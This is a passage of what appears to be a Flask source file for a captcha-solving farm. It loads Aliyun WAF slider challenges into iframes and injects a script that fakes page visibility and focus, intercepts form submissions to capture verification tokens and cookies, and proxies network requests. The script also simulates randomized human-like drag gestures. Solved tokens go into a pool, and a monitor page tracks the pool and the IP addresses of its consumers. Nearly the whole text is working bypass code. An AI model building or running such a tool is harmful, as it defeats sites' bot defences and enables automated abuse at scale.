    html = SOLVER_HTML.replace('__PORT__', str(PORT))
    return Response(html, content_type='text/html; charset=utf-8')

@app.route('/multi')
def page_multi():
    n = max(1, min(20, int(request.args.get('n', 4))))
    auto_reset = int(request.args.get('reset', CYCLE_EVERY))
    frames = ''.join(
        f'<iframe src="/" data-slot="{i}" id="f{i}"></iframe>'
        for i in range(n)
    )
    return f"""<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Solver ({n}x)</title>
<style>
body{{background:#0d0f12;color:#e8edf2;font:13px/1.45 system-ui;margin:0;padding:6px;
  display:flex;flex-direction:column;height:100vh;box-sizing:border-box;gap:6px;}}
#bar{{flex-shrink:0;display:flex;gap:8px;align-items:center;padding:6px 12px;
  background:#131619;border:1px solid #242a30;border-radius:6px;}}
#bar a{{color:#98a4b0;text-decoration:none;padding:4px 8px;border-radius:4px;font-family:monospace;font-size:11px;}}
#bar a:hover{{background:#1b2025;color:#e8edf2;}}
#killBtn{{margin-left:auto;background:transparent;border:1px solid #3a2526;color:#c2605f;
  padding:6px 12px;border-radius:5px;cursor:pointer;font-size:11px;}}
#grid{{flex:1;min-height:0;display:grid;gap:6px;
  grid-template-columns:repeat(auto-fill,minmax(360px,1fr));
  grid-auto-rows:minmax(0,1fr);overflow:auto;}}
#grid iframe{{width:100%;height:100%;border:1px solid #242a30;border-radius:6px;background:#080a0c;}}
</style></head><body>

<div id="bar">
  <a href="/multi?n=2">2x</a>
  <a href="/multi?n=4">4x</a>
  <a href="/multi?n=6">6x</a>
  <a href="/multi?n=8">8x</a>
  <a href="/multi?n=10">10x</a>
  <a href="/multi?n=20">20x</a>
  <button id="killBtn" onclick="killReset()">Kill &amp; Reset</button>
</div>
<div id="grid">{frames}</div>

<script>
(function(){{
  const N={n};
  async function killReset(){{
    try{{ await fetch('/api/kill',{{method:'POST'}}); }}catch(e){{}}
    for(let i=0;i<N;i++){{
      const f=document.getElementById('f'+i);
      if(f) f.src=f.src;
    }}
  }}
  window.killReset=killReset;
}})();
</script></body></html>"""

@app.route('/monitor')
def page_monitor():
    if request.args.get('key', '') != MONITOR_KEY:
        return '<div style="font:20px monospace;padding:40px;color:#f44">* Invalid Key</div>', 403
    return Response(MONITOR_HTML, content_type='text/html; charset=utf-8')

SOLVER_HTML = r"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Solver</title>
<style>
body{{background:#0d0f12;color:#e8edf2;font:13px/1.5 system-ui;margin:0;padding:0;
  display:flex;flex-direction:column;height:100vh;}}
#stats{{flex-shrink:0;display:flex;gap:8px;padding:8px 12px;background:#131619;
  border-bottom:1px solid #242a30;font-size:11px;}}
#stats span{{display:flex;gap:5px;padding:0 10px;border-right:1px solid #1b2025;}}
#stats b{{font-family:monospace;font-size:13px;}}
#s-state{{padding:3px 8px;border:1px solid;border-radius:3px;font-family:monospace;font-size:10px;}}
#waf-container{{flex:1;position:relative;overflow:hidden;background:#080a0c;}}
#waf-container iframe{{width:100%;height:100%;border:none;}}
#panel{{flex-shrink:0;max-height:132px;overflow-y:auto;padding:8px 12px;background:#131619;
  border-top:1px solid #242a30;font-family:monospace;font-size:11.5px;}}
#panel>div{{display:flex;gap:9px;padding:1px 0;}}
#panel .ts{{color:#8b96a3;}}
</style></head><body>

<div id="stats">
  <span>Solved <b id="s-ok" style="color:#3ddc84">0</b></span>
  <span>Failed <b id="s-fl" style="color:#ff5a5f">0</b></span>
  <span>Cycle <b id="s-cycle" style="color:#6aa9ff">0/0</b></span>
  <span id="s-state" style="color:#ffc247">INIT</span>
</div>
<div id="waf-container"></div>
<div id="panel"></div>

<script>
(function(){{
  const panel = document.getElementById('panel');
  function slog(msg, cls){{
    const d = document.createElement('div');
    d.className = cls || 'ok';
    const ts = document.createElement('span');
    ts.className = 'ts';
    ts.textContent = new Date().toTimeString().slice(0,8);
    const body = document.createElement('span');
    body.textContent = msg;
    d.appendChild(ts); d.appendChild(body);
    panel.appendChild(d);
    panel.scrollTop = 1e9;
    if(panel.children.length > 100) panel.removeChild(panel.firstChild);
  }}
  let myOk = 0, myFail = 0, LOCAL_PORT = '__PORT__';
  const $ok = document.getElementById('s-ok');
  const $fl = document.getElementById('s-fl');
  const $cycle = document.getElementById('s-cycle');
  const $state = document.getElementById('s-state');
  function setState(s, color){{ $state.textContent = s; $state.style.color = color; }}

  async function solveLoop(){{
    while(true){{
      setState('FETCHING', '#ffc247');
      let waf;
      try {{
        const r = await fetch('/api/waf');
        waf = await r.json();
      }} catch(e) {{
        slog('fetch err: '+e.message, 'fl');
        await new Promise(r => setTimeout(r, 1000));
        continue;
      }}
      if(!waf.ok){{
        if(waf.error === 'cycle_reset'){{ location.reload(); return; }}
        slog('WAF err: '+(waf.error||'unknown'), 'fl');
        await new Promise(r => setTimeout(r, 1000));
        continue;
      }}
      const sessId = waf.sid || '???';
      slog('Session: '+sessId.slice(0,12)+'…', 'info');

      setState('SOLVING', '#ffc247');
      const result = await injectAndSolve(waf);

      if(result && result.type === 'solved'){{
        myOk++; $ok.textContent = myOk;
        slog('SOLVED #'+myOk+' asig='+result.u_asig.slice(0,20)+'...', 'ok');
        await fetch('/api/token', {{method:'POST', headers:{{'Content-Type':'application/json'}},
          body: JSON.stringify({{
            u_atoken: result.u_atoken || '',
            u_asig: result.u_asig || '',
            cookies: {{...(waf.cookies||{{}}), ...(result.cookies||{{}})}},
            ts: result.ts, sid: waf.sid||'', pending_id: waf.pending_id||''
          }})
        }});
        setState('SOLVED', '#3ddc84');
        await new Promise(r => setTimeout(r, 100));
      }} else {{
        myFail++; $fl.textContent = myFail;
        slog('Failed: '+(result?.reason||'timeout'), 'fl');
        await fetch('/api/fail', {{method:'POST'}});
        setState('FAILED', '#ff5a5f');
        await new Promise(r => setTimeout(r, 300));
      }}
    }}
  }}

  function injectAndSolve(waf){{
    return new Promise(resolve => {{
      const container = document.getElementById('waf-container');
      container.innerHTML = '';
      const iframe = document.createElement('iframe');
      container.appendChild(iframe);
      for(const [name,value] of Object.entries(waf.cookies||{{}})){{
        document.cookie = name+'='+value+'; path=/; SameSite=Lax';
      }}
      let done = false;
      const finish = (data) => {{
        if(done) return;
        done = true;
        window.removeEventListener('message', onMsg);
        clearTimeout(timer);
        resolve(data);
      }};
      const onMsg = (e) => {{
        if(!e.data || !e.data.type) return;
        switch(e.data.type){{
          case 'solved': finish(e.data); break;
          case 'failed': finish({{type:'failed', reason: e.data.reason||'solve_failed'}}); break;
          case 'log': slog(e.data.msg, e.data.cls||'info'); break;
        }}
      }};
      window.addEventListener('message', onMsg);
      const timer = setTimeout(()=>finish({{type:'failed', reason:'timeout'}}), 60000);
      try{{
        const doc = iframe.contentDocument || iframe.contentWindow.document;
        let script = SOLVE_JS
          .replace(/__WAFSID__/g, waf.sid||'')
          .replace(/__PENDINGID__/g, waf.pending_id||'')
          .replace(/__PORT__/g, LOCAL_PORT);
        doc.open();
        doc.write(script + waf.html);
        doc.close();
      }}catch(e){{
        slog('iframe err: '+e.message, 'fl');
        finish({{type:'failed', reason:'iframe_error'}});
      }}
    }});
  }}

  const SOLVE_JS = `
<div id="sp" style="display:none"></div>
<script>
(function(){{
  const WAF_SID = '__WAFSID__';
  const PENDING_ID = '__PENDINGID__';
  const LOCAL_PORT = '__PORT__';
  function sleep(ms){{ return new Promise(r => setTimeout(r, ms)); }}
  try{{Object.defineProperty(document,'hidden',{{get:()=>false}});}}catch(e){{}}
  try{{Object.defineProperty(document,'visibilityState',{{get:()=>'visible'}});}}catch(e){{}}
  document.hasFocus = () => true;

  const _sub = HTMLFormElement.prototype.submit;
  HTMLFormElement.prototype.submit = function(){{
    const url = this.action || '';
    const m1 = url.match(/u_atoken=([^&]+)/), m2 = url.match(/u_asig=([^&]+)/);
    if(m1 && m2){{
      const tok = decodeURIComponent(m1[1]), sig = decodeURIComponent(m2[1]);
      const ck = {{}};
      try{{ document.cookie.split(';').forEach(c => {{
        const [k,...v] = c.trim().split('=');
        if(k) ck[k.trim()] = v.join('=');
      }}); }}catch(e){{}}
      parent.postMessage({{type:'solved', u_atoken:tok, u_asig:sig, cookies:ck,
        ts:Date.now()/1000, full_url:url, pending_id:PENDING_ID}}, '*');
      return;
    }}
    _sub.call(this);
  }};

  const _o = XMLHttpRequest.prototype.open;
  const _s = XMLHttpRequest.prototype.send;
  const _setH = XMLHttpRequest.prototype.setRequestHeader;
  XMLHttpRequest.prototype.open = function(method, url){{
    this._origMethod = method;
    this._origUrl = url || '';
    this._origHeaders = {{}};
    if(url && !url.startsWith('/') && !url.startsWith('http://localhost') && !url.startsWith('about:')){{
      this._proxyMode = true;
      return _o.call(this, 'POST', 'http://localhost:'+LOCAL_PORT+'/api/proxy');
    }}
    this._proxyMode = false;
    return _o.apply(this, arguments);
  }};
  XMLHttpRequest.prototype.setRequestHeader = function(name, value){{
    if(this._proxyMode){{ this._origHeaders[name] = value; return; }}
    return _setH.apply(this, arguments);
  }};
  XMLHttpRequest.prototype.send = function(body){{
    if(this._proxyMode){{
      _setH.call(this, 'Content-Type', 'application/json');
      const proxyBody = JSON.stringify({{
        sid: WAF_SID, url: this._origUrl, method: this._origMethod || 'GET',
        body: typeof body === 'string' ? body : null, headers: this._origHeaders || {{}}
      }});
      return _s.call(this, proxyBody);
    }}
    return _s.apply(this, arguments);
  }};

  const _fetch = window.fetch;
  window.fetch = function(input, opts){{
    const url = typeof input === 'string' ? input : (input && input.url ? input.url : '');
    if(url && !url.startsWith('/') && !url.startsWith('http://localhost') && !url.startsWith('about:')){{
      const method = (opts && opts.method) || 'GET';
      const body = (opts && opts.body) || null;
      const hdrs = {{}};
      if(opts && opts.headers){{
        if(typeof opts.headers.forEach === 'function') opts.headers.forEach((v,k)=>{{hdrs[k]=v;}});
        else Object.keys(opts.headers).forEach(k=>{{hdrs[k]=opts.headers[k];}});
      }}
      return _fetch.call(window, 'http://localhost:'+LOCAL_PORT+'/api/proxy', {{
        method:'POST', headers:{{'Content-Type':'application/json'}},
        body: JSON.stringify({{sid:WAF_SID, url:url, method:method,
          body:typeof body==='string'?body:null, headers:hdrs}})
      }});
    }}
    return _fetch.apply(window, arguments);
  }};

  function drag(){{
    return new Promise(res => {{
      const sl = document.querySelector('#aliyunCaptcha-sliding-slider');
      const wr = sl && (sl.closest('#aliyunCaptcha-sliding-wrapper') || sl.parentElement);
      if(!sl || !wr){{ res(false); return; }}
      const sb = sl.getBoundingClientRect(), wb = wr.getBoundingClientRect();
      const sx = sb.x + sb.width/2, sy = sb.y + sb.height/2;
      const dist = Math.min(290, Math.max(40, wb.width - sb.width || 280));
      if(dist < 5){{ res(false); return; }}
      const R = (a,b) => a + Math.random() * (b-a);
      const pts = [];
      let x = 0;
      const ae = dist * R(0.28, 0.4);
      for(let i = 0; i < 2 + ~~(Math.random()*2); i++){{
        x += R(3, 7) * (1 + i*0.6);
        if(x > ae){{ x = ae; break; }}
        pts.push({{x, d: R(12, 25)}});
      }}
      const nf = 4 + ~~(Math.random()*4);
      let rm = dist - x;
      for(let i = 0; i < nf; i++){{
        const s = rm/(nf-i) * R(0.8, 1.2);
        if(s < 4 || x+s >= dist-1) break;
        x += s;
        pts.push({{x, d: R(4, 9)}});
      }}
      pts.push({{x: dist+R(1.5, 4), d: R(12, 22)}});
      pts.push({{x: dist+R(-1, 1), d: R(10, 18)}});
      pts.push({{x: dist, d: R(5, 10)}});

      let _touchOk = false;
      try {{ new TouchEvent('touchstart',{{touches:[],changedTouches:[]}}); _touchOk = true; }} catch(e){{}}
      const mk = (x, y) => {{
        try{{ return new Touch({{identifier:1, target:sl, clientX:x, clientY:y,
          screenX:x, screenY:y, pageX:x, pageY:y, radiusX:6, radiusY:6, force:0.8}}); }}catch(e){{ return null; }}
      }};
      const fire = (t, x, y) => {{
        if(_touchOk){{
          const tc = mk(x, y), tl = tc ? [tc] : [];
          try {{ sl.dispatchEvent(new TouchEvent(t==='s'?'touchstart':t==='e'?'touchend':'touchmove',
            {{touches:t==='e'?[]:tl, changedTouches:tl, bubbles:true, cancelable:true}})); }} catch(e){{}}
        }}
        try {{ sl.dispatchEvent(new MouseEvent(t==='s'?'mousedown':t==='e'?'mouseup':'mousemove',
          {{clientX:x, clientY:y, bubbles:true, cancelable:true, button:0}})); }} catch(e){{}}
      }};
      fire('s', sx, sy);
      let i = 0;
      const go = () => {{
        if(i >= pts.length){{ fire('e', sx+dist, sy); setTimeout(()=>res(true), 200); return; }}
        const p = pts[i];
        const w = 2.6 * Math.sin(Math.PI * Math.min(p.x/dist, 1));
        fire('m', sx+p.x, sy + w * (p.x >= dist ? 0.3 : 0.55 + Math.random()*0.45));
        i++; setTimeout(go, p.d);
      }};
      setTimeout(go, R(15, 30));
    }});
  }}

  async function solve(){{
    let ok = false;
    for(let i = 0; i < 30; i++){{
      if(document.querySelector('#aliyunCaptcha-sliding-slider')){{ ok = true; break; }}
      await sleep(200);
    }}
    if(!ok){{ parent.postMessage({{type:'failed', reason:'no_slider'}}, '*'); return; }}

    for(let att = 0; att < 5; att++){{
      parent.postMessage({{type:'log', msg:'Drag ('+(att+1)+'/5)...', cls:'info'}}, '*');
      if(!await drag()){{ break; }}

      let done = false;
      for(let p = 0; p < 30; p++){{
        await sleep(100);
        if(!document.querySelector('#aliyunCaptcha-sliding-slider')){{ done = true; break; }}
        if(document.cookie.includes('acw_sc__v2') || document.cookie.includes('acw_tc')){{ done = true; break; }}
      }}
      if(done){{
        parent.postMessage({{type:'log', msg:'Solved!', cls:'ok'}}, '*');
        await sleep(400);
        return;
      }}
      if(att < 4){{
        await sleep(500);
        let ok2 = false;
        for(let j = 0; j < 10; j++){{
          if(document.querySelector('#aliyunCaptcha-sliding-slider')){{ ok2 = true; break; }}
          await sleep(200);
        }}
        if(!ok2) break;
      }}
    }}
    parent.postMessage({{type:'failed', reason:'ms_slider'}}, '*');
  }}

  if(document.readyState === 'complete') setTimeout(solve, 200);
  else window.addEventListener('load', () => setTimeout(solve, 200));
}})();
<\/script>`;

  fetch('/api/status').then(r => r.json()).then(j => {{
    if(j && j.solve_reset_every) $cycle.textContent = '0/' + j.solve_reset_every;
    if(j && j.port) LOCAL_PORT = String(j.port);
    slog('Solver ready - port ' + LOCAL_PORT, 'ok');
  }}).catch(() => slog('Solver ready', 'ok'));
  solveLoop();
}})();
</script>
</body></html>"""

MONITOR_HTML = """<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Monitor</title>
<style>
:root{
  --paper:#0d0f12; --panel:#131619; --line:#242a30; --line-soft:#1b2025;
  --ink:#e8edf2; --ink-2:#98a4b0; --ink-3:#8b96a3;
  --pass:#3ddc84; --fail:#ff5a5f; --live:#ffc247; --info:#6aa9ff;
  --mono:ui-monospace,Consolas,monospace;
}
*{margin:0;padding:0;box-sizing:border-box}
body{background:var(--paper);color:var(--ink);font:13px/1.5 system-ui;
  padding:18px 20px 28px;max-width:1400px;margin:0 auto;}
h1{display:flex;align-items:center;gap:9px;font-size:15px;font-weight:600;
  padding-bottom:14px;margin-bottom:16px;border-bottom:1px solid var(--line);}
.stats{display:grid;grid-template-columns:repeat(6,1fr);border:1px solid var(--line);
  border-radius:8px;overflow:hidden;margin-bottom:16px;background:var(--panel);}
.s{padding:13px 15px;border-right:1px solid var(--line-soft);background:var(--panel);}
.s:last-child{border-right:none}
.s .n{font-family:var(--mono);font-size:21px;font-weight:600;margin-bottom:3px;color:var(--ink);}
.s .l{font-size:9.5px;color:var(--ink-3);text-transform:uppercase;letter-spacing:.09em;}
.s.ok .n{color:var(--pass)} .s.fl .n{color:var(--fail)} .s.pl .n{color:var(--live)}
.s.rt .n{color:var(--info)} .s.sr .n{color:var(--ink)} .s.us .n{color:var(--ink-2)}
.row{display:grid;grid-template-columns:1.15fr 1fr;gap:14px;margin-bottom:14px}
h3{font-size:9.5px;color:var(--ink-3);text-transform:uppercase;letter-spacing:.1em;margin-bottom:7px;}
.box{background:var(--panel);border:1px solid var(--line);border-radius:8px;overflow:hidden;}
.log{height:240px;overflow-y:auto;padding:9px 12px;font-family:var(--mono);font-size:11.5px;line-height:1.75;}
.log>div{display:flex;gap:9px;padding:1px 0}
.log .ok{color:var(--pass)} .log .fl{color:var(--fail)}
.log .ts{color:var(--ink-3);flex-shrink:0}
table{width:100%;border-collapse:collapse;font-size:11.5px}
th{color:var(--ink-3);font-size:9.5px;text-transform:uppercase;padding:9px 12px;
  text-align:left;border-bottom:1px solid var(--line);background:var(--panel);}
td{padding:7px 12px;border-bottom:1px solid var(--line-soft);color:var(--ink-2)}
tr:last-child td{border-bottom:none}
.mono{font-family:var(--mono);font-size:11px;color:var(--ink)}
.tag{display:inline-block;padding:1px 7px;border-radius:3px;font-size:9.5px;font-weight:600;}
.tag-g{background:rgba(61,220,132,.1);color:var(--pass);border:1px solid rgba(61,220,132,.22)}
.tag-r{background:rgba(255,90,95,.1);color:var(--fail);border:1px solid rgba(255,90,95,.22)}
.tag-b{background:rgba(106,169,255,.1);color:var(--info);border:1px solid rgba(106,169,255,.22)}
.empty{text-align:center;padding:22px;color:var(--ink-3);font-size:11px;font-family:var(--mono)}
@media (max-width:1000px){
  .stats{grid-template-columns:repeat(3,1fr)}
  .row{grid-template-columns:1fr}
}
</style></head><body>

<h1>Solver Monitor</h1>

<div class="stats">
  <div class="s ok"><div class="n" id="ok">0</div><div class="l">Solved</div></div>
  <div class="s fl"><div class="n" id="fl">0</div><div class="l">Failed</div></div>
  <div class="s pl"><div class="n" id="pl">0</div><div class="l">Pool</div></div>
  <div class="s rt"><div class="n" id="rt">0</div><div class="l">Rate / min</div></div>
  <div class="s sr"><div class="n" id="sr">0%</div><div class="l">Success</div></div>
  <div class="s us"><div class="n" id="us">0</div><div class="l">Consumers</div></div>
</div>

<div class="row">
  <div><h3>Event log</h3><div class="box"><div class="log" id="lg"></div></div></div>
  <div><h3>Consumers</h3><div class="box" style="max-height:240px;overflow-y:auto">
    <table><thead><tr><th>IP</th><th>Count</th><th>Last</th></tr></thead><tbody id="ct"></tbody></table>
    <div class="empty" id="ct-e">no consumers</div></div></div>
</div>

<div class="row">
  <div><h3>Token pool (__TTL__s TTL)</h3><div class="box" style="max-height:190px;overflow-y:auto">
    <table><thead><tr><th>Token</th><th>Age</th><th>Remaining</th></tr></thead><tbody id="pa"></tbody></table>
    <div class="empty" id="pa-e">pool empty</div></div></div>
  <div><h3>Recent tokens</h3><div class="box" style="max-height:190px;overflow-y:auto">
    <table><thead><tr><th>#</th><th>asig</th></tr></thead><tbody id="tk"></tbody></table>
    <div class="empty" id="tk-e">none yet</div></div></div>
</div>

<script>
function fmt(s){if(s<60)return s+'s';if(s<3600)return~~(s/60)+'m';return~~(s/3600)+'h '+~~(s%3600/60)+'m';}
async function poll(){try{
  const r=await fetch('/api/monitor?key=__KEY__'),d=await r.json();
  document.getElementById('ok').textContent=d.solved||0;
  document.getElementById('fl').textContent=d.failed||0;
  document.getElementById('pl').textContent=d.pool||0;
  document.getElementById('rt').textContent=d.rate||0;
  document.getElementById('sr').textContent=(d.success_rate||0)+'%';
  document.getElementById('us').textContent=d.unique_consumers||0;
  document.getElementById('lg').innerHTML=(d.log||[]).map(function(e){
    return '<div class="'+(e.ok?'ok':'fl')+'"><span class="ts">'+e.ts+'</span><span>'+e.msg+'</span></div>';
  }).join('');
  const ct=document.getElementById('ct'),cte=document.getElementById('ct-e');
  if(d.consumers&&d.consumers.length){cte.style.display='none';ct.innerHTML=d.consumers.map(function(c){
    return '<tr><td class="mono">'+c.ip+'</td><td><span class="tag tag-b">'+c.count+'</span></td><td>'+(c.last===0?'now':c.last+'s')+'</td></tr>';
  }).join('');}else{cte.style.display='';ct.innerHTML='';}
  const pa=document.getElementById('pa'),pae=document.getElementById('pa-e');
  if(d.pool_ages&&d.pool_ages.length){pae.style.display='none';pa.innerHTML=d.pool_ages.map(function(p){
    return '<tr><td class="mono">'+p.asig+'</td><td>'+p.age+'s</td><td>'+p.remaining+'s</td></tr>';
  }).join('');}else{pae.style.display='';pa.innerHTML='';}
  const tk=document.getElementById('tk'),tke=document.getElementById('tk-e');
  if(d.recent&&d.recent.length){tke.style.display='none';tk.innerHTML=d.recent.map(function(t,i){
    return '<tr><td>'+(i+1)+'</td><td class="mono">'+(t.u_asig||'').slice(0,24)+'...</td></tr>';
  }).join('');}else{tke.style.display='';tk.innerHTML='';}
}catch(e){}}
poll();setInterval(poll,2000);
</script></body></html>"""

MONITOR_HTML = MONITOR_HTML.replace('__TTL__', str(TOKEN_EXPIRY)).replace('__KEY__', MONITOR_KEY)

if __name__ == '__main__':
    print(f"  \033[92m* Server running on port {PORT}\033[0m")
    app.run(host='0.0.0.0', port=PORT, threaded=True, use_reloader=False)
